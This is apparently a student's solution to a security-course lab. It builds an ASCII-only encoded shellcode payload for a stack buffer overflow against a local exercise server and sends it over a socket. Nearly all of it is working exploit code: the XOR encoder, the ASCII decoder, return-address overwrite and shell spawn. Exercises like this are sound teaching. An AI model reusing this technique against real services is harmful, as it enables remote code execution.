import functools
import os
import socket
import traceback
import q2
import struct

from infosec.core import assemble, smoke
from typing import Tuple, Iterable


HOST = '127.0.0.1'
SERVER_PORT = 8000
LOCAL_PORT = 1337


ASCII_MAX = 0x7f


def warn_invalid_ascii(selector=None):
    selector = selector or (lambda x: x)

    def decorator(func):
        @functools.wraps(func)
        def result(*args, **kwargs):
            ret = func(*args, **kwargs)
            if any(c > ASCII_MAX for c in selector(ret)):
                smoke.warning(f'Non ASCII chars in return value from '
                              f'{func.__name__} at '
                              f'{"".join(traceback.format_stack()[:-1])}')
            return ret
        return result
    return decorator


def get_raw_shellcode():
    return q2.get_shellcode()


@warn_invalid_ascii(lambda result: result[0])
def encode(data: bytes) -> Tuple[bytes, Iterable[int]]:
    """Encode the given data to be valid ASCII.

    As we recommended in the exercise, the easiest way would be to XOR
    non-ASCII bytes with 0xff, and have this function return the encoded data
    and the indices that were XOR-ed.

    Tips:
    1. To return multiple values, do `return a, b`

    Args:
        data - The data to encode

    Returns:
        A tuple of [the encoded data, the indices that need decoding]
    """
    xor_byte = 0xff
    check_byte = 0x7f
    indices = []
    encoded = []
    for i in range (len(data)):
        to_add = data[i]
        if to_add > check_byte:
            to_add ^= xor_byte
            indices.append(i)
        encoded.append(to_add)
    return bytes(encoded), indices
            
    raise NotImplementedError()


@warn_invalid_ascii()
def get_decoder_code(indices: Iterable[int]) -> bytes:
    """This function returns the machine code (bytes) of the decoder code.

    In this question, the "decoder code" should be the code which decodes the
    encoded shellcode so that we can properly execute it. Assume you already
    have the address of the shellcode, and all you need to do here is to do the
    decoding.

    Args:
        indices - The indices of the shellcode that need the decoding (as
        returned from `encode`)

    Returns:
         The decoder coder (assembled, as bytes)
    """
    decoder = []
    
    # bl = 0xff
    decoder += assemble.assemble_data("PUSH 0") 
    decoder += assemble.assemble_data("POP EBX") # EBX = 0 without MOV which is not ASCII-suitable (trick from recitation)
    decoder += assemble.assemble_data("DEC EBX") # EBX = 0xffffffff -> bl = 0xff (DEC is ASCII-suitable)

    to_add = indices[0]
    add_eax = b'\x05\x7f\x00\x00\x00' # ADD AEX, imm32 is ASCII-suitable (with 127)
    xor_bl = assemble.assemble_data("XOR byte ptr [EAX], BL")
    for i in range(len(indices)):
        while to_add >= 127: # Avoiding increasing EAX by number bigger than 127 
            decoder += add_eax
            to_add -= 127
        if to_add > 0:
            to_add_32 = to_add.to_bytes(4, 'little')
            add_eax = b'\x05' + to_add_32 # ADD EAX, remain (using imm32 so add's opcode is ascii-suitable)
            decoder += add_eax
        decoder += xor_bl
        if i < len(indices)-1: # Not the last iteration
            to_add = indices[i+1]-indices[i]
    return bytes(decoder)
    raise NotImplementedError()


@warn_invalid_ascii()
def get_ascii_shellcode() -> bytes:
    """This function returns the machine code (bytes) of the shellcode.

    In this question, the "shellcode" should be the code which if we put EIP to
    point at, it will open the shell. Since we need this shellcode to be
    entirely valid ASCII, the "shellcode" is made of the following:

    - The instructions needed to find the address of the encoded shellcode
    - The encoded shellcode, which is just the shellcode from q2 after encoding
      it using the `encode()` function we defined above
    - The decoder code needed to extract the encoded shellcode

    As before, this does not include the size of the message sent to the server,
    the return address we override, the nop slide or anything else!

    Tips:
    1. This function is for your convenience, and will not be tested directly.
       Feel free to modify it's parameters as needed.
    2. Use the `assemble` module to translate any additional instructions into
       bytes.

    Returns:
         The bytes of the shellcode.
    """
    q2_shellcode = get_raw_shellcode()
    encoded, indices = encode(q2_shellcode)
    calc_eax = []
    calc_eax += assemble.assemble_data("PUSH ESP")
    calc_eax += assemble.assemble_data("POP EAX") # Same trick: EAX = ESP
    sub_eax = b'\x2d\x7f\x00\x00\x00' # SUB EAX, imm32 is ASCII-suitable (with 127)
    to_sub = len(encoded) + 4 # ESP is right above the return address after RET
    while to_sub >= 127: # Avoiding decreasing EAX by number bigger than 127 
        calc_eax += sub_eax
        to_sub -= 127
    if to_sub > 0: 
        to_sub_32 = to_sub.to_bytes(4, 'little') 
        sub_eax = b'\x2d' + to_sub_32 # SUB EAX, remain (using imm32 so sub's opcode is ascii-suitable)
        calc_eax += sub_eax
    decoder = get_decoder_code(indices)
    return bytes(calc_eax) + decoder + encoded
    raise NotImplementedError()


@warn_invalid_ascii(lambda payload: payload[4:-5])
def get_payload() -> bytes:
    """This function returns the data to send over the socket to the server.

    This includes everything - the 4 bytes for size, the nop slide, the
    shellcode, the return address (and the zero at the end).

    WARNINGS:
    0. Don't delete this function or change it's name/parameters - we are going
       to test it directly in our tests, without running the main() function
       below.

    Returns:
         The bytes of the payload.
    """
    offset = 1040
    start_address = 0xbfffdcfc
    ascii_shellcode = get_ascii_shellcode()
    padded = ascii_shellcode.rjust(offset, bytes([0x37])) # Pad with AAAs on the left
    message = struct.pack('>I', 1045) + padded + struct.pack('<I', start_address) + bytes([0x00]) 
    return message
    raise NotImplementedError()


def main():
    # WARNING: DON'T EDIT THIS FUNCTION!
    payload = get_payload()
    conn = socket.socket()
    conn.connect((HOST, SERVER_PORT))
    try:
        conn.sendall(payload)
    finally:
        conn.close()


if __name__ == '__main__':
    main()
